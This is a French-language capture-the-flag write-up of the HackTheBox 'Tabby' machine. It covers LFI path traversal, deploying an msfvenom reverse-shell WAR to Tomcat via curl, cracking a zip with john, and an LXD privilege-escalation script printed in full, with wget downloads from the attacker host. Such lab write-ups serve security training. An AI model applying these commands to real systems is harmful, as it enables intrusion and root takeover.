---
description: >-
  Tabby HackTheBox Easy Linux machine writeup covering local file inclusion (LFI), abusing Tomcat Virtual Host Manager, abusing Tomcat Text-Based Manager - Deploy Malicious War (Curl Method), and LXD exploitation (privilege escalation), with practical commands, foothold analysis, and privilege escalation notes.
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Tabby HackTheBox Writeup
{% embed url="https://app.hackthebox.com/machines/259" %}

{% hint style="warning" %}
**Skills:**

* Local File Inclusion (LFI)
* Abusing Tomcat Virtual Host Manager
* Abusing Tomcat Text-Based Manager - Deploy Malicious War (Curl Method)
* LXD Exploitation (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Création de l'espace de travail :**

Nous établirons notre espace de travail en créant trois dossiers pour stocker les contenus importants, les exploits et les résultats de la reconnaissance à l'aide de Nmap.

<figure><img src="../../../.gitbook/assets/image (2370).png" alt="" width="563"><figcaption></figcaption></figure>

**Vérification de la Connectivité VPN**

Vérification de la connexion VPN pour assurer une communication stable avec la machine cible.

<figure><img src="../../../.gitbook/assets/image (2371).png" alt="" width="563"><figcaption></figcaption></figure>

**Recherche des ports ouverts avec Nmap :**

Exploration des ports ouverts et exportation dans le fichier "allPorts" dans le répertoire Nmap:

```bash
nmap -p- --open -sS --min-rate 5000 -vvv -n -Pn 10.10.10.194 -oG allPorts
```

<figure><img src="../../../.gitbook/assets/image (2372).png" alt="" width="563"><figcaption></figcaption></figure>

**Analyse des ports ouverts avec extractPorts:**

Utilisation de la fonction extractPorts pour afficher de manière synthétique les ports ouverts et les copier dans le clipboard.

<figure><img src="../../../.gitbook/assets/{BFA1CD5D-7748-4641-9C03-DFAD8AB69D96}.png" alt="" width="563"><figcaption></figcaption></figure>

**Scan de la version des ports avec Nmap:**

Utilisation de Nmap pour scanner la version des ports et extraction des informations dans le fichier "targeted" :

```bash
nmap -sCV -p22,80,8080 10.10.10.194 -oN targeted
```

<figure><img src="../../../.gitbook/assets/image (2373).png" alt=""><figcaption></figcaption></figure>

Pour résoudre les noms de domaine en adresses IP via DNS, on insère dans le fichier `/etc/hosts` le nom de domaine associé à son adresse IP

<figure><img src="../../../.gitbook/assets/{A239EF23-5885-411A-8319-EB1CD962D75B}.png" alt=""><figcaption></figcaption></figure>

### **Port 80:**

<figure><img src="../../../.gitbook/assets/{5686326E-9AD0-4F76-97C2-DE86DCD0540A}.png" alt=""><figcaption></figcaption></figure>

**Recherche de répertoires :**

Nous utilisons Gobuster pour rechercher des répertoires sur le site:

```bash
gobuster dir -u http://megahosting.htb -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 100
```

* **Résultats :** `assets`, `files`, et `server-status`.

<figure><img src="../../../.gitbook/assets/{787DADF9-C271-43C5-B964-C9BB9DF3D5D9}.png" alt=""><figcaption></figcaption></figure>

Recherche sous-domaines:

```bash
gobuster vhost -u http://megahosting.htb -w /usr/share/SecLists/Discovery/DNS/subdomains-top1million-110000.txt -t 100 | grep -v "400"
```

<figure><img src="../../../.gitbook/assets/image (2375).png" alt=""><figcaption></figcaption></figure>

## Vulnerability LFI:

Accédez au fichier vulnérable `new.php` via une variable `?file` dans le dossier `statement`.

<figure><img src="../../../.gitbook/assets/image (2376).png" alt=""><figcaption></figcaption></figure>

**Test de l’inclusion de fichier local (LFI)** :

`http://megahosting.htb/news.php?file=../../../../etc/passwd`

<figure><img src="../../../.gitbook/assets/{D84773D7-856D-428F-9FDD-E64DB0DB6AA0}.png" alt=""><figcaption></figcaption></figure>

* **Résultat :** Accès au fichier `/etc/passwd`, révélant deux utilisateurs : `ash` et `root`.

**Tentative d'accès à la clé SSH privée** d’Ash :

`?file=../../../../../../../home/ash/.ssh/id_rsa`

* **Résultat :** Accès refusé.

<figure><img src="../../../.gitbook/assets/image (2377).png" alt=""><figcaption></figcaption></figure>

**Recherche de ports internes** via le fichier `/proc/net/tcp` pour identifier les services cachés :

<figure><img src="../../../.gitbook/assets/image (2378).png" alt=""><figcaption></figcaption></figure>

**Recherche de ports internes** via le fichier `/proc/net/tcp` pour identifier les services cachés :

```bash
curl -s -X GET "http://megahosting.htb/news.php?file=../../../../../../../proc/net/tcp" |
awk 'NR>1 { 
    # Toma el campo local_address
    split($2, addr_port, ":");
    
    # Convierte la dirección a formato IP
    hex_addr = addr_port[1];
    ip = sprintf("%d.%d.%d.%d", 
                 strtonum("0x" substr(hex_addr, 7, 2)), 
                 strtonum("0x" substr(hex_addr, 5, 2)), 
                 strtonum("0x" substr(hex_addr, 3, 2)), 
                 strtonum("0x" substr(hex_addr, 1, 2)));

    # Convierte el puerto a decimal
    port = strtonum("0x" addr_port[2]);
    
    # Imprime el resultado en formato IP:Puerto
    printf "%s:%d\n", ip, port;
}'
```

**Résultat :** Découverte du port interne `34650`

<figure><img src="../../../.gitbook/assets/image (2379).png" alt="" width="563"><figcaption></figcaption></figure>

### **Exploitation du Virtual Host Manager de Tomcat (Port 8080)**

**Accès à Tomcat** via le port 8080 et recherche des informations d’authentification. Par défaut, celles-ci sont stockées dans `/etc/tomcat9/tomcat-users.xml` ou `usr/share/tomcat9/etc/tomcat-users.xml`

<figure><img src="../../../.gitbook/assets/image (2380).png" alt=""><figcaption></figcaption></figure>

**Credentials** trouvés :

`username = tomcat`

`password = $3cureP4s5w0rd123!`

<figure><img src="../../../.gitbook/assets/image (2381).png" alt=""><figcaption></figcaption></figure>

**Tentative d'accès** à `/manager/html` renvoyant une erreur 403.<br>

<figure><img src="../../../.gitbook/assets/{277ABB6A-B0D7-4AD1-AE99-FC955717ECA7}.png" alt=""><figcaption></figcaption></figure>

1. **Alternative via `/host-manager/html`**, mais incapacité de créer une application avec un fichier `.war`.

{% embed url="https://www.certilience.fr/2019/03/tomcat-exploit-variant-host-manager/" %}

<figure><img src="../../../.gitbook/assets/{41962656-3540-4B34-80B9-647AA6E89572}.png" alt=""><figcaption></figcaption></figure>

### **Exploitation du Text-Based Manager de Tomcat**

**Lister les applications en ligne de commande** :

```bash
curl -u 'tomcat:$3cureP4s5w0rd123!' -s -X GET "http://megahosting.htb:8080/manager/text/list"
```

<figure><img src="../../../.gitbook/assets/image (2382).png" alt=""><figcaption></figcaption></figure>

**Création d'un fichier WAR pour Reverse Shell** avec `msfvenom` :

{% code overflow="wrap" fullWidth="false" %}
```bash
msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.10.14.7 LPORT=443 -f war -o reverse.war
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2383).png" alt="" width="563"><figcaption></figcaption></figure>

**Déploiement du fichier WAR** via Curl :

{% code overflow="wrap" %}
```bash
curl -s -u 'tomcat:$3cureP4s5w0rd123!' "http://megahosting.htb:8080/manager/text/deploy?path=/reverse" --upload-file reverse.war
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/image (2384).png" alt=""><figcaption></figcaption></figure>

**Écoute pour la connexion reverse shell**

```bash
nc -nlvp 443 
```

**Accès au reverse shell** via l’URL `http://megahosting.htb:8080/reverse`.

<figure><img src="../../../.gitbook/assets/image (2385).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2386).png" alt="" width="563"><figcaption></figcaption></figure>

#### Traitement du Terminal

Une fois que vous avez accès au serveur Linux, voici les commandes à effectuer pour le traitement en terminal

```bash
script /dev/null -c bash
#contrôle Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

#### Cela permettra de travailler de manière beaucoup plus efficace et surtout plus confortable. <a href="#cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable" id="cela-permettra-de-travailler-de-maniere-beaucoup-plus-efficace-et-surtout-plus-confortable"></a>

## Privilege Escalation:

**Exploration du dossier `/var/www/html`**\
En examinant le contenu de ce dossier, nous découvrons un dossier `files` contenant un fichier de sauvegarde : `16162020_backup.zip`.

**Transfert du fichier `.zip` vers la machine locale**

Pour faciliter l'analyse, nous transférons le fichier compressé vers notre machine locale en démarrant un serveur HTTP avec Python :

```bash
python3 -m http.server 655
```

<figure><img src="../../../.gitbook/assets/{CF8C7E91-3503-4E8C-9C9C-EEA6AABC5318}.png" alt=""><figcaption></figcaption></figure>

### Brute Force .zip File:

**Décompression du fichier `.zip` - Bruteforce du mot de passe**\
Le fichier `.zip` est protégé par un mot de passe.

<figure><img src="../../../.gitbook/assets/image (1148).png" alt="" width="563"><figcaption></figcaption></figure>

**Extraction du hash avec `zip2john`** :

Nous allons donc utiliser zip2john pour extraire le hash

```bash
zip2john 16162020_backup.zip > hash
```

<figure><img src="../../../.gitbook/assets/image (1149).png" alt=""><figcaption></figcaption></figure>

**Cracking du mot de passe avec `john`** :

<pre class="language-bash"><code class="lang-bash"><strong>john -w:/usr/share/SecLists/Passwords/Leaked-Databases/rockyou.txt hash
</strong></code></pre>

**Résultat** : Mot de passe trouvé - `admin@it`.

<figure><img src="../../../.gitbook/assets/image (1150).png" alt=""><figcaption></figcaption></figure>

**Décompression et analyse du contenu**\
Utilisez le mot de passe pour décompresser l'archive :

<figure><img src="../../../.gitbook/assets/image (1151).png" alt="" width="563"><figcaption></figcaption></figure>

La décompression crée un dossier `var` contenant peu de fichiers utiles. Cependant, le mot de passe `admin@it` fonctionne également pour l’utilisateur `ash` sur la machine cible.

### Flag User.txt

<figure><img src="../../../.gitbook/assets/image (1152).png" alt="" width="563"><figcaption></figcaption></figure>

### LXD Exploitation:

**Identification de l'appartenance de l'utilisateur `ash` au groupe `lxd`** :

En vérifiant les groupes auxquels l'utilisateur `ash` appartient, on remarque qu'il fait partie du groupe `lxd`, ce qui permet d'exploiter LXC pour obtenir des privilèges root.

<figure><img src="../../../.gitbook/assets/image (2387).png" alt=""><figcaption></figcaption></figure>

**Téléchargement et préparation de l'exploit** :

Utilisez `searchsploit` pour obtenir le script d'exploitation correspondant à la vulnérabilité LXC (CVE-2020-16941)

<figure><img src="../../../.gitbook/assets/{FE887AA8-8542-4A4A-A1DA-D821C4ADA147}.png" alt="" width="563"><figcaption></figcaption></figure>

Ce script permet d'exploiter la vulnérabilité LXC pour exécuter des commandes avec des privilèges élevés.

**Contenu du script d'exploitation (46978.sh)** :

<pre class="language-bash"><code class="lang-bash">#!/usr/bin/env bash

<strong>function helpPanel(){
</strong>  echo -e "\nUsage:"
  echo -e "\t[-f] Filename (.tar.gz alpine file)"
  echo -e "\t[-h] Show this help panel\n"
  exit 1
}

function createContainer(){
  lxc image import $filename --alias alpine &#x26;&#x26; lxd init --auto
  echo -e "[*] Listing images...\n" &#x26;&#x26; lxc image list
  lxc init alpine privesc -c security.privileged=true
  lxc config device add privesc giveMeRoot disk source=/ path=/mnt/root recursive=true
  lxc start privesc
  lxc exec privesc sh
  cleanup
}

function cleanup(){
  echo -en "\n[*] Removing container..."
  lxc stop privesc &#x26;&#x26; lxc delete privesc &#x26;&#x26; lxc image delete alpine
  echo " [√]"
}

set -o nounset
set -o errexit

declare -i parameter_enable=0; while getopts ":f:h:" arg; do
  case $arg in
    f) filename=$OPTARG &#x26;&#x26; let parameter_enable+=1;;
    h) helpPanel;;
  esac
done

if [ $parameter_enable -ne 1 ]; then
  helpPanel
else
  createContainer
fi
</code></pre>

* Le script permet de créer un conteneur LXC avec des privilèges élevés, ce qui nous permet d'obtenir un accès root sur la machine cible.

**Téléchargement du fichier d'image Alpine et du script:**

Clonez le repository contenant les fichiers nécessaires à l'exploitation et transférez-les à votre machine via un serveur HTTP local.

```bash
git clone https://github.com/saghul/lxd-alpine-builder
```

Démarrez un serveur HTTP local pour servir le fichier et le script

```bash
python3 -m http.server 80
```

Sur votre machine cible, téléchargez le script et le fichier d'image :

```bash
cd /tmp
wget http://10.10.14.7/46978.sh
wget http://10.10.14.7/alpine-v3.13-x86_64-20210218_0139.tar.gz
```

<figure><img src="../../../.gitbook/assets/{1C54AE33-E047-4798-8C04-ACDA4DDA239B}.png" alt=""><figcaption></figcaption></figure>

**Mise à jour du PATH** :

Adaptez le `PATH` pour s'assurer que les commandes LXC sont correctement interprétées.

```bash
export PATH=/home/jordan/.local/bin:/snap/bin:/usr/sandbox:/opt/nvim-linux64/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games:/usr/share/games:/usr/local/sbin:/usr/sbin:/sbin:/opt/kitty/bin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games:/home/jordan/.fzf/bin:/usr/local/bin
```

**Exécution du script d'exploitation**

Exécutez le script avec le fichier d'image Alpine téléchargé pour exploiter la vulnérabilité et obtenir un shell root :

```bash
./lxd.sh -f alpine-v3.13-x86_64-20210218_0139.tar.gz
```

<figure><img src="../../../.gitbook/assets/{40FA85B2-C6C6-42B7-BA8B-3E519C7A01F9}.png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/image (2388).png" alt=""><figcaption></figcaption></figure>

Pour sortir du conteneur, il suffit de se rendre dans le répertoire `/mnt/root`.

### Flag root :)

<figure><img src="../../../.gitbook/assets/image (2389).png" alt="" width="563"><figcaption></figcaption></figure>

<figure><img src="../../../.gitbook/assets/{1980878D-751C-4338-8C66-69C65FFF334B}.png" alt="" width="522"><figcaption></figcaption></figure>
